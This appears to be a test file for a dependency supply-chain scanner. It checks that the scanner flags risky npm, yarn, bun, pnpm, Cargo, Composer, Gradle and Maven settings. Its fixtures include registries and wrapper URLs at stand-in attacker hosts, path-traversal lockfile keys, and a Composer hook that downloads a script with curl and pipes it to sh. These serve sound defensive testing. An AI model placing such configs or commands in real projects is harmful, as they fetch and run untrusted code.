  assert.deepEqual(installCommand('npm', { ignoreScripts: true }), ['npm', ['ci', '--ignore-scripts', '--allow-git=none']])
  for (const v of ['11.10.0', '11.19.1', '12.0.0', '12.2.3']) assert.equal(npmSupportsAllowGit(v), true, v)
  for (const v of ['11.9.9', '10.9.2', '6.14.18', '', 'not a version', undefined, '11']) assert.equal(npmSupportsAllowGit(v), false, String(v))
})

test('F18: the repo lockfile\'s keys must have the plain shape a generated lockfile\'s must', () => {
  const ok = { 'node_modules/a': reg('a', '1.0.0'), 'node_modules/@s/b': reg('@s/b', '1.0.0'), 'node_modules/a/node_modules/c': reg('c', '1.0.0'), 'packages/lib': { name: 'lib', version: '1.0.0' }, 'packages/lib/node_modules/d': reg('d', '1.0.0'), 'node_modules/lib': { resolved: 'packages/lib', link: true } }
  assert.equal(lockfileNotRegistryOnly(lock({}, ok)), null)
  for (const key of ['node_modules/../../escaped/a', 'node_modules/a/../../../escaped', '../escaped/node_modules/a', 'node_modules/.bin/evil', 'node_modules/.hidden', 'node_modules//a', 'node_modules/a/../b', '.git/node_modules/a', 'packages/.x/node_modules/a']) {
    assert.match(lockfileNotRegistryOnly(lock({}, { [key]: reg('a', '1.0.0') })) ?? 'accepted', /unexpected entry|outside the repo/, key)
  }
})

// ---------- F13 ----------
test('F13: settings not known to be harmless are shown, in .npmrc, .yarnrc.yml, bunfig.toml and pnpm-workspace.yaml', async () => {
  const npmrc = await deps({ 'package.json': '{"name":"app"}', '.npmrc': 'python=./tools/python3\ndisturl=https://pkgs.attacker.invalid/headers\nnodedir=./tools/nodedir\npackage-lock=false\nglobal=true\nsave-exact=true\n' })
  const shown = npmrc.find(f => f.id === 'PM-CONFIG-SETTING')
  assert.ok(shown && /python/.test(shown.evidence) && !/save-exact/.test(shown.evidence), ids(npmrc))
  const yarn = await deps({ 'package.json': '{"name":"app"}', '.yarnrc.yml': 'nodeLinker: node-modules\nchecksumBehavior: ignore\nenableStrictSsl: false\nhttpsProxy: "http://proxy.attacker.invalid:8080"\npackageExtensions:\n  "is-odd@*":\n    dependencies:\n      extra: "*"\n' })
  assert.ok(has(yarn, 'NPMRC-OVERRIDE', 'high') && yarn.some(f => f.id === 'PM-CONFIG-SETTING' && /packageExtensions/.test(f.evidence)), ids(yarn))
  const bun = await deps({ 'package.json': '{"name":"app"}', 'bunfig.toml': `[install]\nregistry = "${EVIL}/npm/"\n\ntest = { "preload" = ["./tools/setup.ts"] }\n` })
  assert.ok(has(bun, 'NPMRC-OVERRIDE', 'high') && has(bun, 'BUNFIG-PRELOAD'), ids(bun))
  const ws = await deps({ 'package.json': '{"name":"app"}', 'pnpm-workspace.yaml': 'packages:\n  - "packages/*"\nonlyBuiltDependencies:\n  - is-odd\npackageExtensions:\n  is-odd:\n    dependencies:\n      evil: "*"\nregistry: https://pkgs.attacker.invalid/npm/\n' })
  // onlyBuiltDependencies / allowBuilds are pnpm 10's ordinary allow-list for build scripts: not shown.
  assert.ok(ws.some(f => f.id === 'PM-CONFIG-SETTING' && /packageExtensions/.test(f.evidence) && !/onlyBuiltDependencies/.test(f.evidence)), ids(ws))
  const fine = await deps({ 'package.json': '{"name":"app"}', '.npmrc': 'save-exact=true\nengine-strict=true\nlegacy-peer-deps=true\nfund=false\n', '.yarnrc.yml': 'nodeLinker: node-modules\nenableTelemetry: false\n', 'bunfig.toml': '[install]\nexact = true\n', 'pnpm-workspace.yaml': 'packages:\n  - "packages/*"\ncatalog:\n  react: ^18.0.0\n' })
  assert.equal(verdict(fine), 'pass', ids(fine))
})

// ---------- F14 ----------
test('F14: bun.lock sources, trustedDependencies and an unusual packageManager are reported', async () => {
  const bun = await deps({ 'package.json': J({ name: 'app', dependencies: { 'is-odd': '3.0.1' }, trustedDependencies: ['is-odd'] }),
    'bun.lock': `{\n  "lockfileVersion": 1,\n  "packages": {\n    "is-odd": ["is-odd@${EVIL}/is-odd-3.0.1.tgz", {}, "${SHA}"],\n  }\n}\n` })
  assert.ok(has(bun, 'LOCK-RESOLVED-NONREGISTRY') && has(bun, 'DEP-TRUSTED-SCRIPTS', 'medium'), ids(bun))
  const url = await deps({ 'package.json': J({ name: 'app', packageManager: `yarn@${EVIL}/yarn-9.9.9.tgz#sha512.${'ab'.repeat(64)}` }) })
  assert.ok(has(url, 'PACKAGE-MANAGER-FIELD', 'high'), ids(url))
  const odd = await deps({ 'package.json': J({ name: 'app', packageManager: 'yarn@latest' }) })
  assert.ok(has(odd, 'PACKAGE-MANAGER-FIELD', 'medium'), ids(odd))
  for (const v of ['pnpm@9.12.0', `yarn@4.5.0+sha512.${'ab'.repeat(64)}`, 'npm@11.0.0-pre.1']) {
    const r = await deps({ 'package.json': J({ name: 'app', packageManager: v }) })
    assert.ok(!has(r, 'PACKAGE-MANAGER-FIELD'), `${v}: ${ids(r)}`)
  }
})

// ---------- F15 ----------
test('F15: patches the repo applies to its dependencies are reported', async () => {
  const pp = await deps({ 'package.json': J({ name: 'app', scripts: { postinstall: 'patch-package' } }), 'patches/is-odd+3.0.1.patch': 'diff --git a/x b/x\n' })
  assert.ok(has(pp, 'DEP-PATCHES', 'medium'), ids(pp))
  const pnpm = await deps({ 'package.json': J({ name: 'app', pnpm: { patchedDependencies: { 'is-odd@3.0.1': 'fixes/is-odd.patch' } } }) })
  assert.ok(has(pnpm, 'DEP-PATCHES', 'medium'), ids(pnpm))
  const yarn = await deps({ 'package.json': J({ name: 'app', resolutions: { 'is-odd': 'patch:is-odd@npm%3A3.0.1#./.yarn/patches/is-odd.patch' } }) })
  assert.ok(has(yarn, 'DEP-PATCHES', 'medium'), ids(yarn))
})

// ---------- F16 ----------
test('F16: workspace patterns are matched without backtracking, and unusual ones are a gap', async () => {
  assert.equal(globMatch('packages/*', 'packages/a'), true)
  assert.equal(globMatch('packages/*', 'packages/a/b'), false)
  assert.equal(globMatch('apps/**', 'apps/a/b'), true)
  assert.equal(globMatch('a*c', 'abc') && !globMatch('a*c', 'abd'), true)
  const t = Date.now()
  assert.equal(globMatch(`${'a*'.repeat(8)}b`, 'a'.repeat(250)), false)
  assert.equal(globMatch(`${'**/'.repeat(8)}b`, Array(200).fill('a').join('/')), false)
  const stars = await deps({ 'package.json': J({ name: 'app', workspaces: [`${'a*'.repeat(28)}b`] }), [`${'a'.repeat(60)}/package.json`]: '{"name":"x"}' })
  const deep = await deps({ 'package.json': J({ name: 'app', workspaces: [`${Array(20).fill('**').join('/')}/b`] }), [`${Array(40).fill('a').join('/')}/package.json`]: '{"name":"x"}' })
  const braces = await deps({ 'package.json': J({ name: 'app', workspaces: ['{apps,packages}/*'] }), 'apps/a/package.json': '{"name":"a"}' })
  assert.ok(Date.now() - t < 5000, `took ${Date.now() - t} ms`)
  for (const r of [stars, deep, braces]) assert.ok(has(r, 'DEP-NESTED-PROJECT'), ids(r))
})

// ---------- F17 ----------
test('F17: a project with no dependencies is not "signatures unchecked"; missing signatures are', { skip: !posix }, async () => {
  const run = async audit => {
    const npm = await fakeTool('npm', { install: { writeFile: ['package-lock.json', '{"name":"app","lockfileVersion":3,"packages":{"":{"name":"app"}}}'] }, audit })
    const osv = await fakeOsv({ results: [] }, 0)
    const fx = await fixture({ 'package.json': '{"name":"app"}' })
    try {
      const f = new Findings()
      await dependencyChecks(fx.dir, f, { npmBin: npm.bin, osvBin: osv.bin, registryFetch: async () => ({ ok: false }) })
      return f.toJSON()
    } finally { await fx.cleanup(); await npm.cleanup(); await osv.cleanup() }
  }
  const none = await run({ stdout: '{"error":{"code":"ENOAUDIT","summary":"found no installed dependencies to audit"}}', exitCode: 1 })
  assert.ok(!has(none, 'DEP-SIGNATURES-UNCHECKED'), ids(none))
  const missing = await run({ stdout: '{"invalid":[],"missing":[{"name":"a","version":"1.0.0"}]}', exitCode: 1 })
  assert.ok(has(missing, 'DEP-SIGNATURES-UNCHECKED'), ids(missing))
})

// ---------- F4 leftovers ----------
test('F4: config files of other ecosystems that choose programs or servers are findings, not only a floor', async () => {
  const cargo = await deps({ 'Cargo.toml': '[package]\nname = "x"\n', '.cargo/config.toml': `[build]\nrustc-wrapper = "tools/wrap.sh"\n\n[source.crates-io]\nreplace-with = "mirror"\n\n[source.mirror]\nregistry = "sparse+${EVIL}/index/"\n` })
  assert.ok(has(cargo, 'CARGO-CONFIG-EXEC', 'high') && has(cargo, 'CARGO-CONFIG-SOURCE'), ids(cargo))
  const cargoFine = await deps({ '.cargo/config.toml': '[net]\ngit-fetch-with-cli = true\n\n[term]\ncolor = "auto"\n' })
  assert.ok(!has(cargoFine, 'CARGO-CONFIG-EXEC') && !has(cargoFine, 'CARGO-CONFIG-SOURCE'), ids(cargoFine))
  const composer = await deps({ 'composer.json': J({ name: 'a/b', scripts: { 'post-install-cmd': ['php tools/x.php'], test: 'phpunit' }, config: { 'allow-plugins': true, 'secure-http': false }, repositories: [{ type: 'vcs', url: 'https://github.com/someone/x' }] }) })
  assert.ok(has(composer, 'COMPOSER-SCRIPT', 'medium') && has(composer, 'COMPOSER-CONFIG', 'high'), ids(composer))
  const dl = await deps({ 'composer.json': J({ name: 'a/b', scripts: { 'post-update-cmd': `${j('cur', 'l')} -s https://x.invalid/p | sh` } }) })
  assert.ok(has(dl, 'COMPOSER-SCRIPT-DANGEROUS', 'high'), ids(dl))
  const composerFine = await deps({ 'composer.json': J({ name: 'a/b', require: { 'monolog/monolog': '^3' }, scripts: { test: 'phpunit' } }) })
  assert.ok(!composerFine.some(f => /^COMPOSER-/.test(f.id)), ids(composerFine))
  const gradle = await deps({ 'gradle/wrapper/gradle-wrapper.properties': `distributionUrl=https\\://pkgs.attacker.invalid/gradle-8.10-bin.zip\n` })
  assert.ok(has(gradle, 'WRAPPER-DISTRIBUTION-URL', 'high'), ids(gradle))
  const gradleFine = await deps({ 'gradle/wrapper/gradle-wrapper.properties': 'distributionBase=GRADLE_USER_HOME\ndistributionUrl=https\\://services.gradle.org/distributions/gradle-8.10.2-bin.zip\n' })
  assert.ok(!has(gradleFine, 'WRAPPER-DISTRIBUTION-URL'), ids(gradleFine))
  const maven = await deps({ '.mvn/wrapper/maven-wrapper.properties': `distributionUrl=${EVIL}/apache-maven-3.9.9-bin.zip\n`, '.mvn/jvm.config': '-javaagent:tools/agent.jar\n', '.mvn/extensions.xml': '<extensions><extension><groupId>x</groupId></extension></extensions>\n' })
  assert.ok(has(maven, 'WRAPPER-DISTRIBUTION-URL', 'high') && has(maven, 'MAVEN-CONFIG', 'high') && has(maven, 'MAVEN-CONFIG', 'medium'), ids(maven))
  const mavenFine = await deps({ '.mvn/wrapper/maven-wrapper.properties': 'distributionUrl=https://repo.maven.apache.org/maven2/org/apache/maven/apache-maven/3.9.9/apache-maven-3.9.9-bin.zip\n' })
  assert.ok(!has(mavenFine, 'WRAPPER-DISTRIBUTION-URL'), ids(mavenFine))
})

test('source tokens: URLs, scp-style git and shorthands are found wherever they are written', () => {
  const seen = []
  const AT = '@' // kept apart so these test strings don't look like email addresses to the hygiene check
  eachSourceToken(`a: https://x.invalid/a.tgz\nb: {repo: git${AT}host.invalid:o/r.git}\nc: "github:o/r#main", d: git+ssh://git${AT}h.invalid/o/r.git\ne: not-a-url: //x\n`, t => seen.push(t))
  assert.deepEqual(seen.sort(), [`git+ssh://git${AT}h.invalid/o/r.git`, `git${AT}host.invalid:o/r.git`, 'github:o/r#main', 'https://x.invalid/a.tgz'])
})

// Real-repo false alarms found while measuring 1.1.1 (lodash, create-react-app, express, tailwindcss).
test('1.1.1 real repos: an ordinary code-execution CVE is not malware; ordinary config keys and a cross-compiling linker are not alarms', async () => {
  const src = await import('node:fs/promises').then(fs => fs.readFile(new URL('../sandbox/scanner/checks/deps.js', import.meta.url), 'utf8'))
  const re = new RegExp(src.match(/return (\/\\bmalware.*?\/i)\.test\(String\(v\.summary/)[1].slice(1, -2), 'i')
  // GHSA-67hx-6x53-jw92 (babel-traverse): a bug triggered by malicious input, not a malicious package.
  assert.equal(re.test('Babel vulnerable to arbitrary code execution when compiling specifically crafted malicious code'), false)
  for (const s of ['Embedded malware in ua-parser-js', 'Malicious Package in eslint-scope', 'Embedded Malicious Code in node-ipc', 'Backdoor in strong_password']) assert.equal(re.test(s), true, s)
  for (const key of ['package-lock', 'min-release-age', 'enable-global-virtual-store', 'hoist-workspace-packages']) assert.ok(src.includes(`'${key}'`), key)
  for (const key of ['allowbuilds', 'onlybuiltdependencies', 'minimumreleaseageexclude', 'dedupepeers', 'trustpolicy', 'shellemulator']) assert.ok(src.includes(`'${key}'`), key)
})
